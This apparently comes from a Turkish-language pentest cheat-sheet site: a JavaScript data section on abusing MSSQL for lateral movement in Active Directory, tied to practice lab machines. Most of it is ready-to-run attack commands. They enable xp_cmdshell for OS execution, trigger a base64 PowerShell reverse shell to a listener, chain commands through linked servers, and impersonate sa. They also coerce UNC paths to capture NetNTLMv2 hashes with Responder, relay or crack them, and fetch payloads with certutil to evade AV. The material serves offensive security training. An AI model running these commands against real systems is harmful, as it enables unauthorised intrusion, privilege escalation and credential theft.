/* Section 11 — MSSQL Abuse */
window.GW.push({
  id: "mssql",
  num: 11,
  navTitle: "MSSQL Abuse",
  title: "MSSQL Abuse",
  stage: "lateral",
  intro:
    "<p><strong>1433 açık</strong> ise AD'nin en verimli lateral-movement yüzeylerinden birindesin. MSSQL bir " +
    "servis hesabıyla (çoğunlukla domain kullanıcısı, bazen <code>sa</code>) çalışır ve dört ana suistimal sunar: " +
    "<b>(1) xp_cmdshell</b> ile doğrudan OS komut çalıştırma, <b>(2) linked servers</b> ile başka SQL sunucularına " +
    "zincirleme kimlik, <b>(3) EXECUTE AS / impersonation</b> ile <code>sa</code>'ya yükselme, <b>(4) UNC path</b> " +
    "tetikleyerek servis hesabının NetNTLMv2 hash'ini yakalama.</p>" +
    "<p>Karar akışı: <b>login var mı?</b> → <b>sysadmin miyim?</b> (değilsem impersonate/linked ile ol) → " +
    "<b>xp_cmdshell aç → RCE</b>. RCE yoksa <b>xp_dirtree</b> ile hash yakala. Windows-auth mı SQL-auth mı ayrımı " +
    "kritik: domain cred'i varsa <code>-windows-auth</code>, <code>sa</code>/local login ise <code>--local-auth</code>.</p>",
  callouts: [
    { kind: "tip", text: "**Windows-auth vs SQL-auth:** Domain hesabıyla bağlanıyorsan impacket'te `-windows-auth`, nxc'de default domain. `sa` veya SQL-login ise nxc'de `--local-auth`. Yanlış seçim `Login failed for user` verir — cred doğru olsa bile." },
    { kind: "warn", text: "**xp_cmdshell çift adım:** `sp_configure 'show advanced options',1; RECONFIGURE;` yapmadan `xp_cmdshell`'i açamazsın. mssqlclient.py'da tek komut kısayolu var: `enable_xp_cmdshell`. Elle SQL'de iki adımı da çalıştır." },
    { kind: "tip", text: "**En hızlı yol:** Bir kez login aldıysan `nxc mssql $IP -u $USER -p $PASS -M mssql_priv` ile kimin impersonate edilebileceğini ve sysadmin olup olmadığını tek komutta gör → [[enum]] ile topladığın cred'leri burada dene." }
  ],
  tables: [
    {
      title: "MSSQL Suistimal Karar Tablosu — “bu durumdasın → şunu yap”",
      headers: ["Durum / Sinyal", "Yöntem", "Sonuç"],
      rows: [
        ["Login var + **sysadmin**", "`enable_xp_cmdshell` → `xp_cmdshell`", "Doğrudan OS RCE → [[privesc]]"],
        ["Login var, sysadmin **değil**", "`EXECUTE AS LOGIN` / impersonate", "sysadmin'e yüksel → RCE"],
        ["Linked server görünüyor", "`openquery` / `AT [LINKED]`", "Başka SQL host'ta RCE / zincir → [[pivoting]]"],
        ["sysadmin var, ama xp_cmdshell yasaklı/AV", "`xp_dirtree` UNC → Responder", "Servis hesabı **NetNTLMv2** → [[preauth]]"],
        ["RCE aldın, `svc_sql` olarak", "**SeImpersonate** kontrol et", "Potato → SYSTEM → [[privesc]]"]
      ]
    }
  ],
  techniques: [
    {
      id: "mssql-discovery-login",
      title: "MSSQL Keşif + Login",
      term: "nxc / mssqlclient login",
      when: "🎯 nmap'te <span class='port-open'>1433</span> (bazen 1434/UDP browser) açık. Elinde bir domain cred, sa parolası ya da NTLM hash var ve SQL'e giriş yapmak istiyorsun.",
      prereq: "🧩 1433'e ağ erişimi + en az bir credential: `$USER:$PASS` (domain veya SQL login) ya da PtH için `$HASH`.",
      commands: [
        { label: "nxc", code: "# domain kimliği ile (default = windows-auth)\nnxc mssql $IP -u $USER -p $PASS\n\n# SQL-login (sa gibi) ise --local-auth ZORUNLU\nnxc mssql $IP -u sa -p $PASS --local-auth\n\n# Pass-the-Hash (NTLM)\nnxc mssql $IP -u $USER -H $HASH\n\n# hangi haklara sahibim? (sysadmin? impersonate?)\nnxc mssql $IP -u $USER -p $PASS -M mssql_priv" },
        { label: "impacket", code: "# domain hesabı ile interaktif SQL shell\nimpacket-mssqlclient $DOMAIN/$USER:$PASS@$IP -windows-auth\n\n# SQL-auth (sa) — -windows-auth KOYMA\nimpacket-mssqlclient sa:$PASS@$IP\n\n# Kerberos ticket ile (KRB5CCNAME set)\nimpacket-mssqlclient -k -no-pass $DC_HOST" },
        { label: "SQL", code: "-- bağlandıktan sonra kim olduğumu ve rolümü gör\nSELECT SYSTEM_USER;                 -- login adı\nSELECT USER_NAME();                 -- db kullanıcısı\nSELECT IS_SRVROLEMEMBER('sysadmin'); -- 1 = sysadmin!\nSELECT @@version;                   -- sürüm / OS" }
      ],
      output: "📤 `[+] domain\\user (Pwn3d!)` (nxc'de Pwn3d! = sysadmin) veya interaktif `SQL>` prompt. `IS_SRVROLEMEMBER('sysadmin')=1` görürsen doğrudan RCE yolun açık.",
      next: "🔗 sysadmin isen → **xp_cmdshell ile RCE**. Değilsen → **EXECUTE AS / Impersonation** ile yüksel. Linked server görürsen → **Linked Servers**.",
      stuck: "❌ `Login failed for user` → windows-auth/local-auth karışmış olabilir, ikisini de dene. Kerberos'ta `KRB_AP_ERR_SKEW` → saat senkronu ([[recon]]). `-windows-auth` gerektiği halde SQL-auth denersen SPN/hesap uyuşmaz.",
      boxes: ["Querier", "Manager", "Nagoya", "Vault", "Silo"],
      deeper: "HackTricks → Pentesting MSSQL · S1ckB0y1337 → MSSQL"
    },
    {
      id: "mssql-xp-cmdshell",
      title: "xp_cmdshell ile RCE",
      term: "xp_cmdshell OS exec",
      when: "🎯 `IS_SRVROLEMEMBER('sysadmin')=1` gördün (ya da impersonation ile sysadmin oldun). Artık SQL üzerinden doğrudan OS komutu çalıştırmak istiyorsun.",
      prereq: "🧩 SQL üzerinde **sysadmin** rolü (doğrudan ya da EXECUTE AS ile). xp_cmdshell devre dışıysa açma yetkisi de gerekir (sysadmin verir).",
      commands: [
        { label: "mssqlclient", code: "# impacket shell içinde tek komutla aç\nSQL> enable_xp_cmdshell\n# sonra doğrudan komut\nSQL> xp_cmdshell whoami\nSQL> xp_cmdshell \"whoami /priv\"" },
        { label: "SQL", code: "-- elle açma (advanced options ZORUNLU)\nEXEC sp_configure 'show advanced options', 1; RECONFIGURE;\nEXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;\n\n-- komut çalıştır\nEXEC xp_cmdshell 'whoami';\nEXEC xp_cmdshell 'powershell -c \"hostname; whoami\"';" },
        { label: "PowerShell", code: "-- reverse shell tetikle ($LHOST = kali)\nEXEC xp_cmdshell 'powershell -e <BASE64_ENCODED_REVSHELL>';\n# Kali'de dinle:  nc -lvnp 443\n# base64 üret:  cat rev.ps1 | iconv -t UTF-16LE | base64 -w0" },
        { label: "nxc", code: "# nxc ile tek satır komut (sysadmin ise otomatik açar)\nnxc mssql $IP -u $USER -p $PASS -x \"whoami\"\nnxc mssql $IP -u $USER -p $PASS -X \"$PSCommand\"  # -X = PowerShell" }
      ],
      output: "📤 `xp_cmdshell` çıktısında komut sonucu (ör. `nt service\\mssqlserver` veya `svc_sql`). Reverse shell tetiklersen $LHOST'ta bağlantı düşer.",
      next: "🔗 Shell aldın → hesabın ayrıcalıklarına bak: `SeImpersonatePrivilege` varsa Potato ile SYSTEM → [[privesc]]. Domain lateral için [[dumping]].",
      stuck: "❌ `xp_cmdshell` bulunamıyor → advanced options + RECONFIGURE atlanmış. `SQL Server blocked access` → sysadmin değilsin, önce impersonate et. AV base64 shell'i yakalarsa `xp_cmdshell` ile dosya indirip çalıştırmayı dene (`certutil -urlcache`).",
      boxes: ["Querier", "Nagoya", "Vault", "Manager", "Mailing"],
      deeper: "HackTricks → xp_cmdshell RCE · PayloadsAllTheThings → MSSQL"
    },
    {
      id: "mssql-linked-servers",
      title: "Linked Servers (Zincirleme)",
      term: "linked server RCE chain",
      when: "🎯 Login var ama bu sunucuda sysadmin değilsin; VEYA başka bir SQL host'a atlamak istiyorsun. `sp_linkedservers` çıktısında bir link görüyorsun.",
      prereq: "🧩 Mevcut SQL bağlantısı + tanımlı bir linked server. Linkin karşı tarafta hangi kimlikle map'lendiği (çoğu zaman ayrıcalıklı, hatta sa) önemli.",
      commands: [
        { label: "SQL", code: "-- linked serverları ve remote login bağlamını listele\nEXEC sp_linkedservers;\nSELECT * FROM sys.servers;\nEXEC ('SELECT SYSTEM_USER, IS_SRVROLEMEMBER(''sysadmin'')') AT [LINKED];" },
        { label: "SQL", code: "-- openquery ile linked üzerinde sorgu\nSELECT * FROM openquery(\"LINKED\", 'SELECT @@version');\n\n-- iç içe (double-hop) linked zincir\nSELECT * FROM openquery(\"LINKED1\",\n  'SELECT * FROM openquery(\"LINKED2\", ''SELECT @@version'')');" },
        { label: "SQL", code: "-- linked server üzerinden xp_cmdshell (RPC out gerekli)\nEXEC ('sp_configure ''show advanced options'', 1; RECONFIGURE;') AT [LINKED];\nEXEC ('sp_configure ''xp_cmdshell'', 1; RECONFIGURE;') AT [LINKED];\nEXEC ('xp_cmdshell ''whoami''') AT [LINKED];" },
        { label: "nxc", code: "# nxc modülü ile linked server keşfi\nnxc mssql $IP -u $USER -p $PASS -M mssql_priv\n# mssqlclient içinde:\nSQL> enum_links\nSQL> use_link [LINKED]     # o linke geç, orada exec_as/xp_cmdshell dene" }
      ],
      output: "📤 `EXEC(...) AT [LINKED]` ile karşı sunucunun `SYSTEM_USER`'ı; çoğunlukla linkin diğer ucunda **sysadmin** kimliğiyle çalışırsın → oradan xp_cmdshell RCE.",
      next: "🔗 Linked host'ta RCE aldıysan yeni bir makinedesin → [[pivoting]] ile ağı genişlet, [[dumping]] ile cred topla.",
      stuck: "❌ `RPC out` kapalıysa `AT [LINKED]` ile EXEC çalışmaz — sadece `openquery` okuması yapabilirsin. Çift tırnak escape'i zincirde katlanır (`''` → `''''`); zorlanırsan `mssqlclient` `use_link` komutu escape'i senin yerine halleder.",
      boxes: ["Nagoya", "Hutch", "Vault", "Silo", "Nickel"],
      deeper: "HackTricks → MSSQL Linked Servers · ired.team → SQL linked servers"
    },
    {
      id: "mssql-execute-as",
      title: "EXECUTE AS / Impersonation",
      term: "IMPERSONATE → sysadmin",
      when: "🎯 Login aldın ama `IS_SRVROLEMEMBER('sysadmin')=0`. `mssql_priv` modülü ya da manuel sorgu impersonate edilebilir bir login (özellikle `sa`) gösteriyor.",
      prereq: "🧩 Mevcut login üzerinde `IMPERSONATE` yetkisi bulunan bir hedef login (ör. sa). Bu, çoğu kurulumda yanlış yapılandırma sonucu açık kalır.",
      commands: [
        { label: "SQL", code: "-- kimleri impersonate edebilirim? (server düzeyi)\nSELECT DISTINCT b.name FROM sys.server_permissions a\n  INNER JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id\n  WHERE a.permission_name = 'IMPERSONATE';\n-- db düzeyi impersonate için:\nSELECT name FROM sys.database_principals WHERE type IN ('S','U');" },
        { label: "SQL", code: "-- sa'ya impersonate ol ve doğrula\nSELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin');  -- önce: 0\nEXECUTE AS LOGIN = 'sa';\nSELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin');  -- şimdi: sa / 1\n\n-- artık sysadmin'sin → xp_cmdshell aç\nEXEC sp_configure 'show advanced options', 1; RECONFIGURE;\nEXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;\nEXEC xp_cmdshell 'whoami';\n\nREVERT;  -- kimliği geri al" },
        { label: "nxc", code: "# impersonate edilebilir login'leri otomatik bul\nnxc mssql $IP -u $USER -p $PASS -M mssql_priv\n# mssqlclient içinde:\nSQL> exec_as_login sa\nSQL> enable_xp_cmdshell\nSQL> xp_cmdshell whoami" }
      ],
      output: "📤 `EXECUTE AS LOGIN='sa'` sonrası ikinci sorgu `sa / 1` döner → sysadmin oldun. Buradan xp_cmdshell RCE veya linked server zinciri açılır.",
      next: "🔗 sysadmin oldun → **xp_cmdshell ile RCE** tekniğine dön. RCE alınca host privesc için [[privesc]].",
      stuck: "❌ `Cannot execute as the server principal` → o login üzerinde IMPERSONATE yok, başka hedef dene (db-user düzeyinde `EXECUTE AS USER='dbo'` da olabilir). Zincirleme: bazı kutularda önce bir db-user'a, oradan sa'ya iki adımda geçilir.",
      boxes: ["Manager", "Querier", "Vault", "Nagoya", "Nickel"],
      deeper: "ired.team → SQL Server impersonation · HackTricks → MSSQL EXECUTE AS"
    },
    {
      id: "mssql-unc-hash",
      title: "UNC Path ile Hash Yakalama",
      term: "xp_dirtree UNC coerce",
      when: "🎯 SQL login'in var ama xp_cmdshell yok/AV yiyor/sysadmin değilsin — yine de SQL servis hesabının kimliğini istiyorsun. RCE olmadan hash toplama yöntemi.",
      prereq: "🧩 SQL'de en az `PUBLIC` düzeyinde execute (xp_dirtree çoğu kullanıcıya açıktır) + $LHOST'ta dinleyen Responder/ntlmrelayx. SQL servis hesabı senin SMB'ye out-bound çıkabilmeli.",
      commands: [
        { label: "Responder", code: "# 1) Kali'de NetNTLMv2 yakalayıcıyı başlat\nsudo responder -I tun0 -wv\n# (relay için: ntlmrelayx.py -t ldap://$DC_IP -smb2support)" },
        { label: "SQL", code: "-- 2) SQL'i kendi UNC path'ine yönelt (hash tetikler)\nEXEC master..xp_dirtree '\\\\$LHOST\\share', 1, 1;\n\n-- alternatif prosedürler (biri bloklanırsa diğeri)\nEXEC master..xp_fileexist '\\\\$LHOST\\share\\file';\nEXEC master..xp_subdirs '\\\\$LHOST\\share';" },
        { label: "nxc", code: "# nxc tek komutla coerce (servis hesabı hash'i düşer)\nnxc mssql $IP -u $USER -p $PASS -M mssql_coerce -o LISTENER=$LHOST\n# Responder loglarında:  [SMB] NTLMv2-SSP Hash : svc_sql::CORP:..." },
        { label: "hashcat", code: "# 3) yakalanan NetNTLMv2'yi kır (mod 5600)\nhashcat -m 5600 svc_sql.hash /usr/share/wordlists/rockyou.txt\n# NTLM relay yaptıysan crack gerekmez — doğrudan hedefe auth" }
      ],
      output: "📤 Responder'da `[SMB] NTLMv2-SSP Hash : svc_sql::CORP:...` satırı. hashcat -m 5600 ile parolayı kırarsın; ya da ntlmrelayx ile signing kapalı hedefe relay'lersin.",
      next: "🔗 Kırılan/relay'lenen servis cred'i yeni bir domain hesabıdır → [[preauth]] (roast) ve [[enum]] ile bu kimliği tekrar değerlendir; [[dumping]] için PtH dene.",
      stuck: "❌ Hash gelmiyorsa: SQL host out-bound SMB'ye çıkamıyordur (firewall) — WebDAV/HTTP (`\\\\$LHOST@80\\x`) veya farklı prosedür dene. `xp_dirtree` yetkisi yoksa `xp_fileexist` genelde PUBLIC'e açık. NetNTLMv2 relay ederken hedefte **SMB signing kapalı** olmalı (bkz. [[recon]]/[[preauth]]).",
      boxes: ["Nagoya", "Squid", "Hutch", "Vault", "Mailing"],
      deeper: "HackTricks → MSSQL steal NetNTLM · ired.team → xp_dirtree hash"
    }
  ]
});
